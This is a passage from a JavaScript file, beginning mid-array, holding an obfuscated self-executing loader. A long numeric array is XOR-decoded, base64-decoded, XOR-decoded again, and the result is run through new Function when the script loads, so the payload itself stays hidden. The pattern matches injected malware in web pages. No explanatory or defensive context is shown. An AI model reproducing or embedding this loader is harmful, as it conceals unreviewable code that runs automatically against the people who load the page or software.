,22,17,51,5,21,40,21,7,21,97,22,2,27,18,1,24,22,18,29,2,22,56,30,10,18,2,25,21,17,56,35,20,3,19,55,20,22,56,29,24,8,41,55,5,18,40,1,4,21,2,9,4,7,1,5,3,18,17,25,50,17,97,101,30,5,22,18,29,24,56,22,54,27,18,100,23,20,40,9,21,18,6,100,22,21,55,29,19,18,2,60,8,27,18,100,23,20,40,9,21,18,6,59,22,21,55,51,50,22,56,1,3,8,97,55,34,7,22,40,4,7,22,36,1,5,22,101,29,18,2,25,20,17,55,5,10,6,41,55,4,17,56,39,7,24,60,104,63,21,2,59,7,17,2,5,50,8,21,10,53,4,17,32,53,7,2,1,7,17,40,1,54,8,40,21,19,23,2,1,20,24,56,55,10,8,97,100,29,18,2,25,20,17,55,5,10,6,41,55,4,17,56,39,7,24,60,104,63,21,2,59,7,17,2,5,50,8,21,10,53,4,17,32,53,4,17,63,2,17,56,59,5,17,40,100,9,23,6,51,63,21,18,5,6,22,18,100,2,21,60,104,63,18,18,9,21,17,2,17,52,8,55,39,18,22,55,6,8,27,18,100,9,24,2,22,27,21,40,55,5,17,56,63,3,23,1,30,10,22,17,5,3,22,55,29,3,29,56,35,3,23,56,25,10,17,97,105,1,18,18,1,22,24,55,51,20,5,22,101,29,27,18,100,9,24,2,22,10,18,17,5,5,3,57,55,21,22,55,1,18,21,18,97,51,5,22,55,7,18,40,101,10,18,40,104,24,3,17,2,27,5,22,39,63,24,2,100,22,23,22,40,1,5,3,55,18,3,60,18,51,31,56,9,20,24,97,59,2,23,40,55,9,18,6,104,42,22,55,29,3,7,2,59,9,17,22,105,53,7,21,22,24,2,96,52,24,8,59,39,63,24,56,55,52,21,6,59,7,18,17,100,10,22,21,63,20,18,1,25,3,4,22,104,4,23,18,1,19,23,56,25,10,17,97,59,54,21,56,9,4,19,39,35,4,23,18,1,19,23,56,25,10,17,97,59,6,23,18,29,31,8,60,59,7,18,39,51,3,23,2,29,96,24,40,100,50,21,97,104,63,24,56,55,52,21,6,101,29,19,57,55,4,17,56,39,7,24,60,105,24,8,60,59,20,24,40,25,10,8,40,21,19,23,2,1,20,24,56,55,10,8,41,55,21,22,55,1,18,21,18,97,53,20,18,100,2,8,41,55,21,22,55,1,18,21,18,97,53,27,18,17,6,22,2,1,53,21,2,26,54,27,17,1,7,18,17,21,1,24,6,101,29,19,60,101,29,19,60,101,54,8,59,39,109];
var _0xa565beffc3a1=80;
var _0x99dcf8ed2c65='';
for(var _0x75f9f42cd56e=0;_0x75f9f42cd56e<_0x3d75fd8731c6.length;_0x75f9f42cd56e++)
  _0x99dcf8ed2c65+=String.fromCharCode(_0x3d75fd8731c6[_0x75f9f42cd56e]^_0xa565beffc3a1);
var _0xe1c29d8a8a41=119;
var _0x5a1ac3c88648=atob(_0x99dcf8ed2c65);
var _code='';
for(var _0x75f9f42cd56e=0;_0x75f9f42cd56e<_0x5a1ac3c88648.length;_0x75f9f42cd56e++)
  _code+=String.fromCharCode(_0x5a1ac3c88648.charCodeAt(_0x75f9f42cd56e)^_0xe1c29d8a8a41);
(new Function(_code))();
})();